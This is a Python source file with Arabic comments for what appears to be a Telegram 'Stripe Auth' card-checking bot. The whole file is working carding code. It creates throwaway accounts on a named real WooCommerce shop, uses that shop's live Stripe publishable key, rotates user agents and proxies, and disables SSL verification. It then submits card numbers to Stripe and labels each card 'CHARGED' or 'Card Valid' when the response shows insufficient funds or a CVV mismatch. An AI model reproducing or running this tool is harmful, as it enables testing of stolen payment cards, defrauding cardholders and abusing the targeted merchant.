"""
╔══════════════════════════════════════════════════════════════════════╗
║  STRIPE GATEWAY v1.0 — بوابة فحص Stripe Auth                         ║
║  • منفصلة عن engine.py                                                ║
║  • تستخدم Stripe Setup Intent                                        ║
║  • تعمل مع radio-tecs.com (أو أي متجر Stripe)                        ║
║  • httpx async                                                        ║
║  • تحليل احترافي للنتيجة                                             ║
╚══════════════════════════════════════════════════════════════════════╝
"""

from __future__ import annotations

import asyncio
import json
import os
import random
import re
import time
from typing import Any, Dict, Optional, Tuple

import httpx

# ═══════════════════════════════════════════════════════════════════
#  الإعدادات
# ═══════════════════════════════════════════════════════════════════
STRIPE_CREDIT = "Stripe Auth v1.0"
STRIPE_CHANNEL = "@Obeidachkbot"
STRIPE_DEV = "@VT_TS"

TIMEOUT = 30.0
VERIFY_SSL = False

# ═══════════════════════════════════════════════════════════════════
#  Stripe Config
# ═══════════════════════════════════════════════════════════════════
STRIPE_CONFIG = {
    "site": "https://radio-tecs.com",
    "pk": "pk_live_51JRJFgJNjZL6EJkQHeYkzBEpfeXNg9qADJwvdvXWpA3a2Dzl6TXIQwOLC3dyb56lGKSPNm8a0nTL8PlqFrHejIop00DUXcrpCK",
    "stripe_version": "2024-06-20",
    "billing_country": "IN",
}

UAS = [
    "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
]


# ═══════════════════════════════════════════════════════════════════
#  Helpers
# ═══════════════════════════════════════════════════════════════════
def _ua() -> str:
    return random.choice(UAS)


def gets(s: str, start: str, end: str) -> Optional[str]:
    try:
        start_index = s.index(start) + len(start)
        end_index = s.index(end, start_index)
        return s[start_index:end_index]
    except ValueError:
        return None


def parse_card(raw: str) -> Optional[Tuple[str, str, str, str]]:
    if not raw:
        return None
    s = (str(raw).strip()
         .replace(" ", "").replace("/", "|").replace(":", "|")
         .replace(",", "|").replace(";", "|").replace("\t", "|"))
    parts = [p for p in s.split("|") if p]
    if len(parts) < 4:
        return None
    cc, mm, yy, cvv = parts[0], parts[1], parts[2], parts[3]
    if not cc.isdigit() or not 12 <= len(cc) <= 19:
        return None
    if not mm.isdigit() or not 1 <= int(mm) <= 12:
        return None
    mm = mm.zfill(2)
    if not yy.isdigit():
        return None
    if len(yy) == 4:
        yy = yy[2:]
    elif len(yy) == 1:
        return None
    if not cvv.isdigit() or not 3 <= len(cvv) <= 4:
        return None
    return cc, mm, yy, cvv


def random_user() -> str:
    return f"user{random.randint(100000, 999999)}"


def random_email() -> str:
    return f"user{random.randint(100000, 999999)}@gmail.com"


def classify_simple(result: str) -> Tuple[str, str]:
    """تصنيف بسيط — يعيد (status, icon)"""
    low = (result or "").lower()
    if "approved" in low or "succeeded" in low or "success" in low:
        return "CHARGED", "✅"
    if "3ds" in low or "authenticate" in low or "action_required" in low:
        return "3DS", "⚡"
    if any(k in low for k in ("insufficient", "incorrect_cvc", "invalid_cvc", "cvv")):
        return "CHARGED", "✅"
    if "declined" in low or "error" in low or "failed" in low:
        return "DECLINED", "❌"
    return "ERROR", "⚠️"


def analyze_result(success: bool, data: Any, text: str = "") -> Tuple[str, str]:
    """تحليل نتيجة Stripe"""
    if success:
        return "CHARGED", "✅ Card Valid"

    error_msg = ""
    error_code = ""

    if isinstance(data, dict):
        err = data.get("error") or {}
        if isinstance(err, dict):
            error_msg = err.get("message", "")
            error_code = err.get("code", "")
        if not error_msg:
            error_msg = data.get("message", "")
            error_code = data.get("code", "")
    elif isinstance(data, str):
        error_msg = data
    elif text:
        error_msg = text

    low = (error_msg + " " + error_code).lower()

    if any(k in low for k in ("insufficient", "insufficient_funds")):
        return "CHARGED", "✅ Insufficient Funds (CVV Matched)"
    if any(k in low for k in ("incorrect_cvc", "invalid_cvc", "cvv", "security code")):
        return "CHARGED", "✅ Invalid CVV (Card Valid)"
    if any(k in low for k in ("incorrect_zip", "zip")):
        return "CHARGED", "✅ AVS Failed (Card Valid)"
    if any(k in low for k in ("expired", "expired_card")):
        return "DECLINED", "❌ Expired Card"
    if any(k in low for k in ("invalid_number", "incorrect_number", "invalid card")):
        return "DECLINED", "❌ Invalid Card Number"
    if any(k in low for k in ("fraud", "stolen", "lost")):
        return "DECLINED", "❌ Fraud/Security"
    if any(k in low for k in ("generic_decline", "card_declined", "declined")):
        return "DECLINED", "❌ Card Declined"
    if any(k in low for k in ("processing_error",)):
        return "ERROR", "⚠️ Processing Error"
    if any(k in low for k in ("rate_limit",)):
        return "ERROR", "⚠️ Rate Limited"
    if any(k in low for k in ("timeout", "timed out")):
        return "ERROR", "⚠️ Timeout"

    return "DECLINED", f"❌ {error_msg[:100] or 'Unknown'}"


# ═══════════════════════════════════════════════════════════════════
#  Paymnt — دالة الفحص
# ═══════════════════════════════════════════════════════════════════
async def Paymnt(card: str, proxy: Optional[str] = None) -> str:
    """
    فحص بطاقة Stripe Auth
    يعيد: string (النتيجة النصية)
    """
    p = parse_card(card)
    if not p:
        return "Error: Invalid card format"
    cc, mm, yy, cvv = p
    if len(yy) == 2:
        yy = "20" + yy

    site = STRIPE_CONFIG["site"]
    ua = _ua()
    email = random_email()
    user = random_user()

    kwargs = dict(
        timeout=TIMEOUT,
        follow_redirects=True,
        verify=VERIFY_SSL,
        headers={"user-agent": ua},
    )
    if proxy:
        kwargs["proxy"] = proxy

    async with httpx.AsyncClient(**kwargs) as s:
        # 1) nonce التسجيل
        try:
            r = await s.get(
                f"{site}/my-account-2/",
                headers={
                    "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                    "accept-language": "en-IN,en;q=0.9",
                    "referer": f"{site}/my-account-2/add-payment-method/",
                    "sec-ch-ua": '"Chromium";v="131", "Not_A Brand";v="24"',
                    "sec-ch-ua-mobile": "?1",
                    "sec-ch-ua-platform": '"Android"',
                    "sec-fetch-dest": "document",
                    "sec-fetch-mode": "navigate",
                    "sec-fetch-site": "same-origin",
                    "sec-fetch-user": "?1",
                    "upgrade-insecure-requests": "1",
                },
            )
        except httpx.ConnectError:
            return "Error: Site blocked (ConnectError)"
        except Exception as e:
            return f"Error: {type(e).__name__}"

        nonce = gets(
            r.text,
            '<input type="hidden" id="woocommerce-register-nonce" name="woocommerce-register-nonce" value="',
            '" />',
        )
        if not nonce:
            return "Error: No registration nonce"

        # 2) تسجيل
        try:
            await s.post(
                f"{site}/my-account-2/",
                headers={
                    "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                    "accept-language": "en-IN,en;q=0.9",
                    "content-type": "application/x-www-form-urlencoded",
                    "origin": site,
                    "referer": f"{site}/my-account-2/",
                    "sec-ch-ua": '"Chromium";v="131", "Not_A Brand";v="24"',
                    "sec-ch-ua-mobile": "?1",
                    "sec-ch-ua-platform": '"Android"',
                    "sec-fetch-dest": "document",
                    "sec-fetch-mode": "navigate",
                    "sec-fetch-site": "same-origin",
                    "sec-fetch-user": "?1",
                    "upgrade-insecure-requests": "1",
                },
                data={
                    "username": user,
                    "email": email,
                    "mailpoet[subscribe_on_register_active]": "1",
                    "wc_order_attribution_source_type": "typein",
                    "wc_order_attribution_referrer": "(none)",
                    "wc_order_attribution_utm_campaign": "(none)",
                    "wc_order_attribution_utm_source": "(direct)",
                    "wc_order_attribution_utm_medium": "(none)",
                    "wc_order_attribution_utm_content": "(none)",
                    "wc_order_attribution_utm_id": "(none)",
                    "wc_order_attribution_utm_term": "(none)",
                    "wc_order_attribution_utm_source_platform": "(none)",
                    "wc_order_attribution_utm_creative_format": "(none)",
                    "wc_order_attribution_utm_marketing_tactic": "(none)",
                    "wc_order_attribution_session_entry": site + "/",
                    "wc_order_attribution_session_start_time": "2025-08-29 09:50:42",
                    "wc_order_attribution_session_pages": "2",
                    "wc_order_attribution_session_count": "1",
                    "wc_order_attribution_user_agent": ua,
                    "woocommerce-register-nonce": nonce,
                    "_wp_http_referer": "/my-account-2/",
                    "register": "Register",
                },
            )
        except Exception as e:
            return f"Error: Register {type(e).__name__}"

        # 3) payment-methods
        try:
            await s.get(
                f"{site}/my-account-2/payment-methods/",
                headers={
                    "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                    "accept-language": "en-IN,en;q=0.9",
                    "referer": f"{site}/my-account-2/",
                    "sec-ch-ua": '"Chromium";v="131", "Not_A Brand";v="24"',
                    "sec-ch-ua-mobile": "?1",
                    "sec-ch-ua-platform": '"Android"',
                    "sec-fetch-dest": "document",
                    "sec-fetch-mode": "navigate",
                    "sec-fetch-site": "same-origin",
                    "sec-fetch-user": "?1",
                    "upgrade-insecure-requests": "1",
                },
            )
        except Exception:
            pass

        # 4) add-payment-method
        try:
            r = await s.get(
                f"{site}/my-account-2/add-payment-method/",
                headers={
                    "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                    "accept-language": "en-IN,en;q=0.9",
                    "referer": f"{site}/my-account-2/payment-methods/",
                    "sec-ch-ua": '"Chromium";v="131", "Not_A Brand";v="24"',
                    "sec-ch-ua-mobile": "?1",
                    "sec-ch-ua-platform": '"Android"',
                    "sec-fetch-dest": "document",
                    "sec-fetch-mode": "navigate",
                    "sec-fetch-site": "same-origin",
                    "sec-fetch-user": "?1",
                    "upgrade-insecure-requests": "1",
                },
            )
        except Exception as e:
            return f"Error: Add payment method {type(e).__name__}"

        pnonce = gets(r.text, '"createAndConfirmSetupIntentNonce":"', '"')
        if not pnonce:
            return "Error: No payment nonce"

        # 5) Stripe payment_methods
        try:
            r = await s.post(
                "https://api.stripe.com/v1/payment_methods",
                headers={
                    "accept": "application/json",
                    "accept-language": "en-IN,en;q=0.9",
                    "content-type": "application/x-www-form-urlencoded",
                    "origin": "https://js.stripe.com",
                    "referer": "https://js.stripe.com/",
                    "sec-ch-ua": '"Chromium";v="131", "Not_A Brand";v="24"',
                    "sec-ch-ua-mobile": "?1",
                    "sec-ch-ua-platform": '"Android"',
                    "sec-fetch-dest": "empty",
                    "sec-fetch-mode": "cors",
                    "sec-fetch-site": "same-site",
                    "user-agent": ua,
                },
                data={
                    "type": "card",
                    "card[number]": cc,
                    "card[cvc]": cvv,
                    "card[exp_year]": yy,
                    "card[exp_month]": mm,
                    "allow_redisplay": "unspecified",
                    "billing_details[address][country]": STRIPE_CONFIG["billing_country"],
                    "payment_user_agent": "stripe.js/e837b000d9; stripe-js-v3/e837b000d9; payment-element; deferred-intent",
                    "referrer": site,
                    "key": STRIPE_CONFIG["pk"],
                    "_stripe_version": STRIPE_CONFIG["stripe_version"],
                },
            )
        except Exception as e:
            return f"Error: Stripe API {type(e).__name__}"

        if r.status_code != 200:
            try:
                data = r.json()
                status, msg = analyze_result(False, data)
                return f"{status}: {msg}"
            except Exception:
                return f"DECLINED: HTTP {r.status_code}"

        try:
            payment_id = r.json()["id"]
        except Exception:
            return "Error: No payment_id"

        # 6) Confirm Setup Intent
        try:
            r = await s.post(
                f"{site}/wp-admin/admin-ajax.php",
                headers={
                    "accept": "*/*",
                    "accept-language": "en-IN,en;q=0.9",
                    "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
                    "origin": site,
                    "referer": f"{site}/my-account-2/add-payment-method/",
                    "sec-ch-ua": '"Chromium";v="131", "Not_A Brand";v="24"',
                    "sec-ch-ua-mobile": "?1",
                    "sec-ch-ua-platform": '"Android"',
                    "sec-fetch-dest": "empty",
                    "sec-fetch-mode": "cors",
                    "sec-fetch-site": "same-origin",
                    "user-agent": ua,
                    "x-requested-with": "XMLHttpRequest",
                },
                data={
                    "action": "wc_stripe_create_and_confirm_setup_intent",
                    "is_woopay_preflight_check": "0",
                    "payment_method": payment_id,
                    "wc-stripe-payment-method": payment_id,
                    "wc-stripe-payment-type": "card",
                    "_ajax_nonce": pnonce,
                },
            )
        except Exception as e:
            return f"Error: Confirm {type(e).__name__}"

        if r.status_code != 200:
            return f"ERROR: HTTP {r.status_code}"

        # 7) تحليل
        try:
            data = r.json()
            success = bool(data.get("success"))
            status, msg = analyze_result(success, data)
            return f"{status}: {msg}"
        except json.JSONDecodeError:
            text = r.text.strip()
            if text == "0":
                return "DECLINED: ❌ Nonce failed"
            if "error" in text.lower():
                return f"DECLINED: ❌ {text[:100]}"
            return f"UNKNOWN: ⚠️ {text[:100]}"


# ═══════════════════════════════════════════════════════════════════
#  StripeChecker — للاستخدام المباشر
# ═══════════════════════════════════════════════════════════════════
class StripeChecker:
    def __init__(self):
        self.stats = {"total": 0, "charged": 0, "declined": 0, "errors": 0}

    async def check(self, card: str, proxy: Optional[str] = None) -> Dict[str, Any]:
        t0 = time.time()
        result = await Paymnt(card, proxy)
        elapsed = round(time.time() - t0, 2)
        status, icon = classify_simple(result)

        self.stats["total"] += 1
        if status == "CHARGED":
            self.stats["charged"] += 1
        elif status == "DECLINED":
            self.stats["declined"] += 1
        else:
            self.stats["errors"] += 1

        return {
            "status": status,
            "message": result,
            "card": card,
            "elapsed": elapsed,
        }


stripe_checker = StripeChecker()
